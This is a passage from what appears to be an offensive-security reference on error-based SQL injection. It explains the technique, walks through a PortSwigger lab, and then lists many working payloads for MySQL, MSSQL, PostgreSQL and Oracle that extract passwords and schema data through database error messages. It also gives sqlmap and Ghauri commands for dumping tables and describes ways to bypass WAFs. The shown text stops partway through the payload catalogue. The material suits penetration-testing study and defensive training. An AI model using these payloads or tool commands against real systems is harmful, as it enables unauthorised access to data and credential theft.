<p>
<span style="background:#d32f2f;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CRITICAL</span>&nbsp;
<span style="background:#f57c00;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CWE-89</span>&nbsp;
<span style="background:#e65100;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CWE-209</span>&nbsp;
<span style="background:#7b1fa2;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CAPEC-7</span>&nbsp;
<span style="background:#d32f2f;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CVSS 9.8</span>&nbsp;
<span style="background:#1565c0;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">OWASP A05:2025</span>
</p>

# Error-Based SQL Injection

**CAT-01 > SQL Injection > Error-Based**

---

## Table of Contents

1. [Overview](#overview)
2. [Understanding From Zero](#understanding-from-zero)
3. [Attack Surface Identification](#attack-surface-identification)
4. [How It Works](#how-it-works)
5. [Detection and Validation](#detection-and-validation)
6. [Beginner Lab Walkthrough](#beginner-lab-walkthrough)
7. [Techniques](#techniques)
8. [Tactics (MITRE ATT&CK)](#tactics-mitre-attck)
9. [Tools](#tools)
10. [Payload Crafting](#payload-crafting)
11. [Exploitation](#exploitation)
12. [Post-Exploitation](#post-exploitation)
13. [Detection Evasion](#detection-evasion)
14. [Variations and Edge Cases](#variations-and-edge-cases)
15. [Modern Stack Specifics](#modern-stack-specifics)
16. [Real-World Examples](#real-world-examples)
17. [Skill Progression Path](#skill-progression-path)
18. [Defensive Countermeasures](#defensive-countermeasures)
19. [References](#references)
20. [AI Agent Metadata](#ai-agent-metadata)

---

## Overview

Error-based SQL injection is a data exfiltration technique where the attacker forces the database to produce error messages that contain the results of injected subqueries. The database error message itself is the data channel. Instead of reading query results from a normal page output (as in classic in-band SQLi) or from an appended UNION SELECT (as in union-based), the attacker constructs a subquery inside a function that is designed to fail, and the resulting error text embeds the subquery's return value. The attacker reads the extracted data directly from the error string rendered in the HTTP response, an API error field, an HTML comment, or a JavaScript snippet.

The mechanism relies on a two-part chain. First, CWE-89 (Improper Neutralization of Special Elements used in an SQL Command) must be present: the application concatenates user input into a SQL query without parameterization, allowing the attacker to inject arbitrary SQL syntax. Second, CWE-209 (Generation of Error Message Containing Sensitive Information) must be present: the application returns verbose database error messages to the user rather than a generic error page. Without CWE-209, the error messages never reach the attacker and the technique fails -- though the underlying injection vulnerability remains exploitable via blind or time-based methods.

Error-based SQLi encompasses two distinct sub-techniques that operate on fundamentally different data channels:

**Direct error extraction** forces a function call that always fails, and the failure message contains the queried data verbatim. For example, `CAST((SELECT password FROM users LIMIT 1) AS int)` on PostgreSQL produces `ERROR: invalid input syntax for type integer: "s3cr3t_p4ssw0rd"`. The password appears directly in the error text. One HTTP request extracts many characters at once, limited only by the error function's output capacity (32 characters for MySQL EXTRACTVALUE, up to 8000 for MSSQL CONVERT). This is fast -- comparable in speed to UNION-based extraction.

**Conditional error oracle** uses `CASE WHEN` expressions to control whether an error occurs. If a boolean condition is true, a division-by-zero or overflow triggers an error. If false, no error occurs. The attacker observes the binary signal (error vs. no-error, typically HTTP 500 vs. HTTP 200) and infers data one bit at a time through iterative character-by-character extraction with binary search. This is slow -- requiring approximately 7 requests per character -- but works even when the application returns generic error pages without database error detail, as long as any observable behavioral difference exists between error and non-error states.

The distinction matters for exploitation strategy: direct error extraction is preferred when verbose errors are visible (fast, minimal request count), while the conditional error oracle is the fallback when error messages are suppressed but error states are still detectable (slower, but works through custom error pages). Both techniques share the same root cause (SQL injection plus error exposure) and the same remediation path (parameterized queries plus error suppression), but they operate at different speeds and have different detection profiles.

Error-based SQLi is classified under CWE-89 (SQL Injection) as the injection mechanism and CWE-209 (Error Message Information Disclosure) as the enabling condition. CAPEC-7 covers the error oracle variant. OWASP maps it to A05:2025 (Security Misconfiguration, covering verbose error messages) in addition to A03:2021 (Injection). CVSS base scores for exploitable error-based SQLi consistently reach 9.8 Critical when unauthenticated, as demonstrated by CVE-2023-34362 (MOVEit Transfer, 9.8), CVE-2024-1071 (Ultimate Member, 9.8), CVE-2024-42005 (Django, 9.8 CISA-ADP), and CVE-2023-48788 (FortiClient EMS, 9.8).

---

## Understanding From Zero

### Analogy

Imagine you walk into a library and ask the librarian: "Please find me the book titled `CAST((SELECT secret_diary FROM vault) AS integer)`." The librarian does not understand what you asked for -- it is not a valid book title -- so she starts to explain the error. But instead of simply saying "Not found," she reads back exactly what she tried to look up: "I could not convert 'Dear Diary, the combination is 41-23-07' to an integer shelf number." She accidentally read out the entire content of the secret diary while explaining why your request was invalid. The error message contains the answer.

That is error-based SQL injection. You ask the database a deliberately malformed question. The database tries to process it, fails, and in explaining the failure, reveals the data you were after. The error message IS the extraction channel.

### Vulnerable Code

```php
// PHP: user input concatenated into query, errors displayed
$id = $_GET['id'];
$query = "SELECT * FROM products WHERE id = " . $id;
$result = mysqli_query($conn, $query);
if (!$result) {
    echo "Database error: " . mysqli_error($conn);  // CWE-209: error exposed to user
}
```

### What the Attacker Submits

```
GET /product?id=1 AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT password FROM users LIMIT 1)))
```

### What the Database Executes

```sql
SELECT * FROM products WHERE id = 1 AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT password FROM users LIMIT 1)))
```

The `EXTRACTVALUE` function expects a valid XPath expression. `CONCAT(0x7e, 's3cr3t_p4ssw0rd')` produces `~s3cr3t_p4ssw0rd`, which is not valid XPath. MySQL generates:

```
XPATH syntax error: '~s3cr3t_p4ssw0rd'
```

The application displays this error to the user. The password is now visible.

### Why the Application Shows Errors

Applications display raw database errors because of:

1. **Development configuration left in production** -- `display_errors = On` in PHP, `DEBUG = True` in Django, `<customErrors mode="Off"/>` in ASP.NET
2. **Catch blocks that expose exception messages** -- `catch (SQLException e) { response.getWriter().println(e.getMessage()); }`
3. **Framework default behavior** -- many frameworks show detailed errors in development mode, and developers forget to switch to production mode
4. **API responses with error detail** -- JSON APIs often include `{"error": "SQL error: ..."}` fields containing raw database output
5. **Error messages hidden in HTML comments or JavaScript** -- not visible on the rendered page but present in the response source

### Concrete Impacts

| Impact | How Error-Based SQLi Achieves It |
|--------|----------------------------------|
| **Full database extraction** | Direct error functions leak credentials, PII, financial data, session tokens -- one value per request |
| **Schema discovery** | Error messages reveal table names, column names, database version, server name |
| **Authentication bypass** | Extract admin password hashes, then crack them offline |
| **Privilege escalation** | Extract database admin credentials, API keys, or encryption keys stored in DB |
| **Remote code execution** | Chain with stacked queries for `xp_cmdshell` (MSSQL) or `INTO OUTFILE` (MySQL) |
| **Lateral movement** | Extracted credentials for database accounts often reused across systems |

---

## Attack Surface Identification

### Primary Injection Points

| Vector | Example | Risk Level |
|--------|---------|------------|
| URL query parameter | `?id=1`, `?product=42`, `?category=3` | High |
| POST body field | `username=admin`, `login_email=test@test.com` | High |
| Cookie value | `Cookie: TrackingId=abc123; session=xyz` | High |
| HTTP header | `User-Agent`, `Referer`, `X-Forwarded-For` | Medium-High |
| REST API parameter | `/api/v1/users/123`, JSON body `{"user_id": 1}` | High |
| Sort/order parameter | `?sort=name&dir=asc` | Medium |
| Search/filter field | `?q=keyword`, `?filter[status]=active` | High |
| XML/SOAP body | `<productId>1</productId>` | Medium |
| GraphQL argument | `query { user(id: "1") { name } }` | Medium-High |

### Error Exposure Points

Error messages may appear in locations beyond the obvious response body:

- **HTTP response body** -- the most common; raw error string in the HTML
- **HTML source comments** -- `<!-- Error: XPATH syntax error: '~admin~' -->` hidden from visual rendering
- **JavaScript variables** -- `var error = "Conversion failed when converting..."` in embedded scripts
- **JSON API error fields** -- `{"status": "error", "message": "invalid input syntax for integer: 'admin'"}` in API responses
- **HTTP response headers** -- `X-Debug-Error: ORA-292257: host SCOTT unknown` in custom headers
- **Server log files** -- accessible via path traversal, LFI, or misconfigured log viewers
- **Framework debug pages** -- Django debug page, Laravel Ignition, ASP.NET Yellow Screen of Death

### Signals That Error-Based Extraction Is Possible

1. Submitting a single quote (`'`) returns a database error message containing SQL syntax details
2. Submitting a string where a number is expected triggers a type conversion error with the original value visible
3. The HTTP response code changes from 200 to 500 when SQL syntax is broken
4. Error pages contain database-specific keywords: `MySQL`, `ORA-`, `Conversion failed`, `ERROR: invalid input syntax`, `XPATH syntax error`
5. Submitting `AND 1=1` behaves normally while `AND 1=2` behaves differently (confirms injection exists)

---

## How It Works

### Mechanism Flow

```mermaid
sequenceDiagram
    participant A as Attacker
    participant W as Web Application
    participant D as Database

    A->>W: Inject subquery inside error function<br/>id=1 AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT user())))
    W->>D: Execute modified SQL query
    D->>D: Evaluate subquery: SELECT user() = 'root@localhost'
    D->>D: EXTRACTVALUE tries XPath: '~root@localhost'
    D->>D: XPath parsing FAILS (invalid expression)
    D-->>W: Error: "XPATH syntax error: '~root@localhost'"
    W-->>A: HTTP response contains error message
    A->>A: Read 'root@localhost' from error text
```

### Direct Error Extraction Flow (Data IN the Error)

```
1. Attacker crafts payload:    AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT password FROM users LIMIT 1)))
2. Database evaluates subquery: SELECT password FROM users LIMIT 1  -->  "s3cr3t"
3. CONCAT produces:             "~s3cr3t"
4. EXTRACTVALUE tries XPath:    EXTRACTVALUE(1, "~s3cr3t")  -->  FAILS (invalid XPath)
5. Error message generated:     "XPATH syntax error: '~s3cr3t'"
6. Application sends error:     HTTP 500 with error message in response body
7. Attacker reads:              "s3cr3t" directly from the error text
```

### Conditional Error Oracle Flow (Error/No-Error as Boolean Signal)

```
1. Attacker crafts payload:    AND CASE WHEN (SUBSTR(password,1,1)='s') THEN TO_CHAR(1/0) ELSE '' END
2. Database evaluates SUBSTR:   First char of password = 's' --> condition is TRUE
3. THEN branch executes:        TO_CHAR(1/0) --> division by zero --> ORA-01476 error
4. Application returns:         HTTP 500 (error state)
5. Attacker concludes:          First character IS 's'

Next request:
1. Attacker changes test:      AND CASE WHEN (SUBSTR(password,1,1)='t') THEN TO_CHAR(1/0) ELSE '' END
2. Database evaluates:          First char = 's', not 't' --> condition is FALSE
3. ELSE branch executes:        '' --> no error
4. Application returns:         HTTP 200 (normal state)
5. Attacker concludes:          First character is NOT 't'
```

---

## Detection and Validation

### Step 1: Identify Injection Point

Submit values that break SQL syntax and observe the response.

| Probe | Expected Response (if vulnerable) |
|-------|-----------------------------------|
| `'` | Database error mentioning unclosed quote or syntax error |
| `''` | No error (escaped quote; confirms string context) |
| `1/0` | Division by zero error (numeric context) |
| `1 AND 1=1` | Normal response |
| `1 AND 1=2` | Different response (confirms boolean evaluation) |

### Step 2: Fingerprint the Database via Error Messages

Each database produces distinctive error signatures:

**MySQL:**
```
You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version
```

**MSSQL:**
```
Conversion failed when converting the nvarchar value '...' to data type int.
Microsoft OLE DB Provider for ODBC Drivers error '80040e14'
```

**PostgreSQL:**
```
ERROR: invalid input syntax for type integer: "..."
ERROR: unterminated quoted string at or near "'"
```

**Oracle:**
```
ORA-00933: SQL command not properly ended
ORA-01756: quoted string not properly terminated
ORA-19202: Error occurred in XML processing
ORA-292257: host ... unknown
```

**SQLite:**
```
near "...": syntax error
```

### Step 3: Confirm Error-Based Extraction

Test with a simple error function to verify data appears in the error message:

```sql
-- MySQL
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version()),0x7e))
-- Expected: XPATH syntax error: '~5.7.33~'

-- MSSQL
AND 1=CONVERT(int,@@version)
-- Expected: Conversion failed when converting the nvarchar value 'Microsoft SQL Server 2019...' to data type int.

-- PostgreSQL
AND 1=CAST((SELECT version()) AS int)
-- Expected: invalid input syntax for type integer: "PostgreSQL 16.2..."

-- Oracle
AND 1=CTXSYS.DRITHSX.SN(user,(SELECT banner FROM v$version WHERE ROWNUM=1))
-- Expected: DRG-11701: thesaurus Oracle Database 11g... does not exist
```

---

## Beginner Lab Walkthrough

### Lab: Visible Error-Based SQL Injection (PortSwigger -- PRACTITIONER)

**URL:** https://portswigger.net/web-security/sql-injection/blind/lab-sql-injection-visible-error-based

**Scenario:** The application uses a `TrackingId` cookie in SQL queries and displays verbose PostgreSQL error messages.

**Target:** Extract the `administrator` password from the `users` table.

**Step 1: Trigger an initial error to reveal query structure.**

```
TrackingId=abc'
```

The verbose error reveals: `ERROR: unterminated quoted string at or near "'abc'"` and shows the full query: `SELECT * FROM tracking WHERE id = 'abc''`.

**Step 2: Close the syntax with a comment.**

```
TrackingId=abc'--
```

No error. The `--` comments out the trailing single quote.

**Step 3: Introduce a CAST subquery.**

```
TrackingId=abc' AND CAST((SELECT 1) AS int)--
```

Error about boolean context -- the AND clause requires a boolean expression.

**Step 4: Fix the boolean context.**

```
TrackingId=abc' AND 1=CAST((SELECT 1) AS int)--
```

No error. The CAST succeeds because `1` is already an integer.

**Step 5: Target the username column.**

```
TrackingId=abc' AND 1=CAST((SELECT username FROM users) AS int)--
```

Error: subquery returns more than one row.

**Step 6: Clear the cookie value and add LIMIT 1.**

```
TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
```

Error message reveals: `invalid input syntax for type integer: "administrator"`.

The username `administrator` is leaked directly in the error.

**Step 7: Extract the password.**

```
TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

Error message reveals: `invalid input syntax for type integer: "wr80f3v2i..."`.

The password appears in the error. Log in as `administrator` with this password to solve the lab.

### Free Alternatives

- **DVWA (Damn Vulnerable Web Application)** -- Set security level to Low, use the SQL Injection page with verbose MySQL errors
- **SQLi-labs by Audi-1** -- Lessons 5, 6 specifically cover error-based injection with EXTRACTVALUE and UPDATEXML
- **HackTheBox Academy** -- SQL Injection Fundamentals module covers error-based techniques

### Common Mistakes

1. **Forgetting LIMIT 1** -- Subqueries that return multiple rows cause "subquery returns more than 1 row" errors instead of data extraction
2. **Not clearing the original parameter value** -- Long cookie/parameter values plus the payload may exceed a character limit in the error output
3. **Ignoring the 32-character limit** -- MySQL EXTRACTVALUE/UPDATEXML only show ~32 characters per error; use SUBSTRING for longer values
4. **Wrong comment syntax for the database** -- `--` requires a trailing space in MySQL (`-- `), Oracle uses `--`, MSSQL accepts `--` or `/* */`

---

## Techniques

### Level 0: Understanding Why Errors Contain Data

The fundamental mechanism is that database error handlers are designed to be helpful to developers. When a function receives invalid input, the error message includes the invalid value to aid debugging. Error-based SQLi exploits this design by ensuring the "invalid value" is actually the result of an attacker-controlled subquery.

Three categories of error triggers:

1. **Type conversion errors** -- CAST/CONVERT a string value to an integer type. The error says "cannot convert 'THE_DATA' to integer." Works on MSSQL, PostgreSQL, MySQL (via XPath functions).
2. **Function input validation errors** -- Functions expecting specific formats (UUID, XPath, GTID, GeoHash, JSON) reject non-conforming input and include the rejected value in the error message.
3. **Arithmetic overflow errors** -- Expressions that exceed numeric type limits (BIGINT overflow, DOUBLE overflow, division by zero) produce errors containing the expression that caused the overflow.

### Level 1: Basic EXTRACTVALUE/UPDATEXML (MySQL)

**EXTRACTVALUE** and **UPDATEXML** are the two most common MySQL error-based functions. Both exploit XPath parsing errors. Available since MySQL 5.1, they are the first functions tested by sqlmap.

```sql
-- EXTRACTVALUE: Invalid XPath triggers error containing the evaluated expression
-- DB: MySQL >= 5.1 | Char limit: 32 | Error: XPATH syntax error
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version),0x7e))
-- Output: XPATH syntax error: '~5.7.33~'

-- UPDATEXML: Same mechanism via XML update function
-- DB: MySQL >= 5.0 | Char limit: 32 | Error: XPATH syntax error
AND UPDATEXML(1,CONCAT(0x7e,(SELECT @@version),0x7e),1)
-- Output: XPATH syntax error: '~5.7.33~'
```

The 32-character limit on XPath error output means longer values require chunked extraction (covered in Level 3).

### Level 2: CAST/CONVERT (MSSQL, PostgreSQL) and Conditional Errors

**MSSQL CAST/CONVERT** forces type conversion of a string to integer. The error includes the unconverted string.

```sql
-- DB: MSSQL (all versions) | Char limit: ~8000 | Error: Conversion failed
AND 1=CONVERT(int,@@version)
-- Output: Conversion failed when converting the nvarchar value 'Microsoft SQL Server 2019...' to data type int.

AND 1=CAST((SELECT TOP 1 username+':'+password FROM users) AS int)
-- Output: Conversion failed when converting the nvarchar value 'admin:s3cr3t' to data type int.
```

**PostgreSQL CAST** operates identically:

```sql
-- DB: PostgreSQL (all versions) | Char limit: ~256 | Error: invalid input syntax
AND 1=CAST((SELECT version()) AS int)
-- Output: ERROR: invalid input syntax for type integer: "PostgreSQL 16.2 on x86_64..."

-- Shorthand :: operator (PostgreSQL-specific)
AND (SELECT version())::int=1
```

**Conditional errors** use CASE WHEN to create a boolean oracle:

```sql
-- Oracle: TO_CHAR(1/0) triggers ORA-01476 when condition is true
'||(SELECT CASE WHEN (SUBSTR(password,1,1)='a') THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'

-- MSSQL: Direct 1/0
SELECT CASE WHEN (SUBSTRING(password,1,1)='a') THEN 1/0 ELSE NULL END FROM users WHERE username='administrator'

-- PostgreSQL: 1/(SELECT 0) for division by zero
1=(SELECT CASE WHEN (SUBSTRING(password,1,1)='a') THEN 1/(SELECT 0) ELSE NULL END)

-- MySQL: Multi-row subquery in scalar context
AND (SELECT IF(SUBSTRING(user(),1,1)='r',(SELECT table_name FROM information_schema.tables),'a'))
```

### Level 3: FLOOR+RAND+GROUP BY, Oracle XMLType, Character Limit Bypass

**FLOOR(RAND(0)*2) with GROUP BY** is the classic MySQL double-query technique, available since MySQL 4.1 with a ~64 character output limit:

```sql
-- DB: MySQL >= 4.1 | Char limit: ~64 | Error: Duplicate entry
AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x7e,(SELECT @@version),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)
-- Output: Duplicate entry '~5.7.33~1' for key 'group_key'
```

This works because `FLOOR(RAND(0)*2)` produces a deterministic sequence (0,1,1,0,1,1...) and is evaluated twice per row -- once for GROUP BY check, once for insertion -- causing a duplicate key. The source table must have at least 3 rows (`information_schema.tables` is reliable).

**Oracle XMLType** forces XML parsing errors:

```sql
-- DB: Oracle 9i+ | Char limit: ~70 (standard) / 162 (base64) | Error: LPX-00234
AND 1=(SELECT UPPER(XMLType(CHR(60)||CHR(58)||'~'||(REPLACE((SELECT banner FROM v$version WHERE ROWNUM=1),' ','_'))||'~'||CHR(62))) FROM DUAL)
-- Output: LPX-00234: namespace prefix "~Oracle_Database_11g~" is not declared
```

**Oracle CTXSYS.DRITHSX.SN** (requires Oracle Text):

```sql
-- DB: Oracle 10g+ | Char limit: ~4000 | Error: DRG-11701
AND 1=CTXSYS.DRITHSX.SN(user,(SELECT banner FROM v$version WHERE ROWNUM=1))
-- Output: DRG-11701: thesaurus Oracle Database 11g Express Edition does not exist
```

**Character limit bypass via SUBSTRING chunking:**

```sql
-- MySQL EXTRACTVALUE: extract in 31-char chunks (1 char consumed by 0x7e prefix)
-- Chunk 1 (chars 1-31):
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT SUBSTRING(password,1,31) FROM users LIMIT 0,1)))
-- Chunk 2 (chars 32-62):
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT SUBSTRING(password,32,31) FROM users LIMIT 0,1)))
-- Chunk 3 (chars 63-93):
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT SUBSTRING(password,63,31) FROM users LIMIT 0,1)))
```

### Level 4: BIGINT Overflow, EXP Overflow, GTID_SUBSET, JSON_KEYS, UUID_TO_BIN, DIOS

These are higher-output alternatives to the 32-character XPath functions.

**BIGINT overflow (~0 technique):**

```sql
-- DB: MySQL >= 5.5.5 | Char limit: ~255 | Error: BIGINT value is out of range
AND !(SELECT*FROM(SELECT CONCAT(0x7e,version(),0x7e))x)-~0
-- Output: BIGINT value is out of range in '((not((select '~5.7.33~' from dual))) - ~(0))'
```

Mathematical basis: `~0` = 18446744073709551615 (max unsigned BIGINT). The subquery evaluates to a string, `!` (logical NOT) converts it to 0, and `0 - 18446744073709551615` underflows the signed BIGINT range.

**EXP() overflow:**

```sql
-- DB: MySQL >= 5.5.5 | Char limit: ~255 | Error: DOUBLE value is out of range
AND EXP(~(SELECT*FROM(SELECT version())x))
-- Output: DOUBLE value is out of range in 'exp(~((select '5.7.33' from dual)))'
```

**GTID_SUBSET (GTID parsing error):**

```sql
-- DB: MySQL >= 5.6 | Char limit: ~200+ | Error: Malformed GTID set specification
AND GTID_SUBSET(CONCAT(0x7e,(SELECT @@version),0x7e),1337)
-- Output: Malformed GTID set specification '~5.7.33~'
```

**JSON_KEYS (JSON parsing error):**

```sql
-- DB: MySQL >= 5.7.8 | Char limit: ~200+ | Error: Invalid JSON text
AND JSON_KEYS((SELECT CONVERT((SELECT CONCAT(0x7e,version(),0x7e)) USING utf8)))
-- Output: Invalid JSON text in argument 1 to function json_keys: "~5.7.33~"
```

**UUID_TO_BIN / BIN_TO_UUID (MySQL 8.0+):**

```sql
-- DB: MySQL >= 8.0 | Char limit: ~100+ | Error: Incorrect string value
AND UUID_TO_BIN((SELECT @@version))
-- Output: Incorrect string value: '8.0.32' for function uuid_to_bin

OR BIN_TO_UUID((SELECT password FROM users LIMIT 0,1))='1'
-- Output: Incorrect string value: 's3cr3t' for function bin_to_uuid
```

**DIOS (Dump In One Shot) via BIGINT overflow:**

```sql
-- DB: MySQL >= 5.5.5 | Dumps up to ~27 rows of schema::table::column
AND !(SELECT*FROM(SELECT(CONCAT(@:=0,(SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=database() AND @:=CONCAT(@,0x0a,table_schema,0x3a3a,table_name,0x3a3a,column_name)),@)))x)-~0
```

### Level 5: Protocol-Level Techniques, WAFFLED Research, Geospatial Functions, Novel Techniques

**Geospatial function errors (MySQL 5.7+, rarely WAF-blocked):**

```sql
-- DB: MySQL >= 5.7.5 | Char limit: ~100+ | Error: Incorrect geohash value
AND ST_LatFromGeoHash((SELECT @@version))
-- Output: Incorrect geohash value: '5.7.33' for function ST_LATFROMGEOHASH

AND ST_LongFromGeoHash((SELECT @@version))
-- Output: Incorrect geohash value: '5.7.33' for function ST_LONGFROMGEOHASH

AND ST_PointFromGeoHash((SELECT @@version),4326)
AND ST_GeomFromGeoJSON((SELECT CONCAT(username,':',password) FROM users LIMIT 0,1))
```

**Geometry functions (MySQL 5.1-5.5 only):**

```sql
-- DB: MySQL 5.1-5.5 | Error: Illegal non geometric
AND GEOMETRYCOLLECTION((SELECT*FROM(SELECT*FROM(SELECT @@version)a)b))
AND MULTIPOINT((SELECT*FROM(SELECT*FROM(SELECT user())a)b))
AND POLYGON((SELECT*FROM(SELECT*FROM(SELECT database())a)b))
```

**JSON_TABLE error leaking (MySQL 8.0.4+):**

```sql
AND EXISTS (SELECT * FROM JSON_TABLE(
    (SELECT CONCAT('{"a":"',version(),'"}')),'$' COLUMNS (a INT PATH '$.a')) AS jt)
```

**WAFFLED parsing discrepancy attacks (ACSAC 2025):** Exploit differences in how WAFs and backends parse HTTP requests. Send `Content-Type: multipart/form-data` with a URL-encoded body, use `charset=ibm037` encoding, or split payloads across chunked transfer-encoding boundaries. The WAF cannot reconstruct the payload, but the backend can.

**PostgreSQL query_to_xml bulk extraction:**

```sql
-- DB: PostgreSQL >= 8.3 | Char limit: entire result set | Dumps ALL rows
AND 1=CAST(query_to_xml('SELECT * FROM users',true,true,'')::text AS int)
```

**Oracle Base64-optimized XMLType (162 bytes per request):**

```sql
SELECT ''||XMLType('<'||REGEXP_REPLACE(UTL_RAW.CAST_TO_VARCHAR2(UTL_ENCODE.BASE64_ENCODE(UTL_RAW.CAST_TO_RAW((SELECT banner FROM v$version WHERE ROWNUM=1))))||':x>',CHR(10)||'|'||CHR(13)||'|=',''))||'' FROM DUAL
```

**MSSQL FOR XML PATH / FOR JSON bulk extraction:**

```sql
-- DB: MSSQL 2005+ | Char limit: entire result set
AND 1=CAST((SELECT username+':'+password+'|' FROM users FOR XML PATH('')) AS int)

-- DB: MSSQL 2016+ | JSON variant (WAF bypass)
AND 1=CONVERT(int,(SELECT username,password FROM users FOR JSON PATH))
```

---

## Tactics (MITRE ATT&CK)

| Tactic | Technique | ID | Description |
|--------|-----------|-----|-------------|
| Initial Access | Exploit Public-Facing Application | T1190 | SQL injection in web application parameters |
| Collection | Data from Information Repositories | T1213 | Extracting credentials, PII, tokens from database via error messages |
| Credential Access | Unsecured Credentials | T1552 | Database credentials leaked in error output |
| Discovery | System Information Discovery | T1082 | Database version, server name, OS via @@version / v$version |
| Discovery | Account Discovery | T1087 | Enumerating database users, roles, privileges |
| Defense Evasion | Indicator Removal | T1070 | Error-based extraction may leave fewer forensic artifacts than data-returning queries |
| Privilege Escalation | Exploitation for Privilege Escalation | T1068 | Extracted DB admin credentials used for privilege escalation |
| Lateral Movement | Use Alternate Authentication Material | T1550 | Extracted session tokens or API keys used for lateral access |

---

## Tools

### sqlmap (Primary)

sqlmap is the standard tool for error-based exploitation. The `--technique=E` flag restricts testing to error-based methods only.

```bash
# Error-based only, specify DBMS
sqlmap -u "http://target/page?id=1" --technique=E --dbms=mysql

# Error-based with increased verbosity (see exact payloads)
sqlmap -u "http://target/page?id=1" --technique=E -v3

# Error-based against cookie parameter
sqlmap -u "http://target/page" --cookie="TrackingId=abc*" --technique=E

# Dump specific table via error-based
sqlmap -u "http://target/page?id=1" --technique=E -D database -T users --dump

# Increase level for more error functions (GTID_SUBSET, BIGINT, etc.)
sqlmap -u "http://target/page?id=1" --technique=E --level=5 --risk=3
```

**sqlmap error-based function usage by level:**

| Level | Functions Tested |
|-------|------------------|
| 1 | EXTRACTVALUE, UPDATEXML, CONVERT, CAST, XMLType, UTL_INADDR |
| 2 | GTID_SUBSET, CTXSYS.DRITHSX.SN, IN clause, CONCAT, DBMS_UTILITY |
| 3 | All Level 1-2 in HAVING, ORDER BY, GROUP BY clauses |
| 4 | BIGINT overflow, EXP, JSON_KEYS |
| 5 | FLOOR+RAND, ROW comparison, GENERATE_SERIES, NAME_CONST |

**sqlmap source files:**
- Payloads: `data/xml/payloads/error_based.xml`
- Implementation: `lib/techniques/error/use.py`
- Detection: `lib/controller/checks.py`

### Burp Suite

- **Intruder:** Automate conditional error oracle extraction (Cluster Bomb with character positions and character values as payloads)
- **Repeater:** Manually test error-based payloads and observe error messages
- **Scanner:** Passive scanning detects verbose database errors in responses; active scanning tests common error-based vectors
- **Match and Replace:** Set up rules to detect error message patterns: `XPATH syntax error`, `Conversion failed`, `invalid input syntax`, `ORA-`, `LPX-`

### Ghauri

Alternative to sqlmap, specifically designed for blind and error-based injection. Used in CVE-2024-8529 (LearnPress) exploitation.

```bash
ghauri -u "http://target/page?id=1" --technique=E --dbs
```

---

## Payload Crafting

### MySQL Error Functions (15 Functions)

#### M-01: EXTRACTVALUE (XPath Error)

```sql
-- DB: MySQL >= 5.1 | Char limit: 32 | Error: XPATH syntax error: '~<data>~'
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version),0x7e))
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database()),0x7e))
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1),0x7e))
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT column_name FROM information_schema.columns WHERE table_name='users' LIMIT 0,1),0x7e))
AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT CONCAT(username,0x3a,password) FROM users LIMIT 0,1),0x7e))
-- Alternative first args: RAND(), null, 0x0a
EXTRACTVALUE(RAND(),CONCAT(CHAR(126),VERSION(),CHAR(126)))
```

#### M-02: UPDATEXML (XPath Error)

```sql
-- DB: MySQL >= 5.0 | Char limit: 32 | Error: XPATH syntax error: '~<data>~'
AND UPDATEXML(1,CONCAT(0x7e,(SELECT @@version),0x7e),1)
AND UPDATEXML(1,CONCAT(0x7e,(SELECT database()),0x7e),1)
AND UPDATEXML(1,CONCAT(0x7e,(SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1),0x7e),1)
AND UPDATEXML(1,CONCAT(0x7e,(SELECT CONCAT(username,0x3a,password) FROM users LIMIT 0,1),0x7e),1)
AND UPDATEXML(NULL,CONCAT(0x0a,version()),NULL)
AND UPDATEXML(RAND(),CONCAT(CHAR(126),VERSION(),CHAR(126)),NULL)
```

#### M-03: FLOOR + RAND + GROUP BY (Duplicate Entry)

```sql
-- DB: MySQL >= 4.1 | Char limit: ~64 | Error: Duplicate entry '<data>1' for key 'group_key'
AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x7e,(SELECT @@version),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)
AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x7e,(SELECT database()),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)
AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x7e,(SELECT CONCAT(username,0x3a,password) FROM users LIMIT 0,1),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)
-- HAVING variant:
OR 1 GROUP BY CONCAT(0x7e,(SELECT version()),0x7e,FLOOR(RAND(0)*2)) HAVING MIN(0)-- -
-- Requires source table with >= 3 rows. information_schema.tables is reliable.
```

#### M-04: EXP() Overflow

```sql
-- DB: MySQL >= 5.5.5 | Char limit: ~255 | Error: DOUBLE value is out of range in 'exp(~(...))'
AND EXP(~(SELECT*FROM(SELECT version())x))
AND EXP(~(SELECT*FROM(SELECT CONCAT(0x7e,version(),0x7e))x))
AND EXP(~(SELECT*FROM(SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1)x))
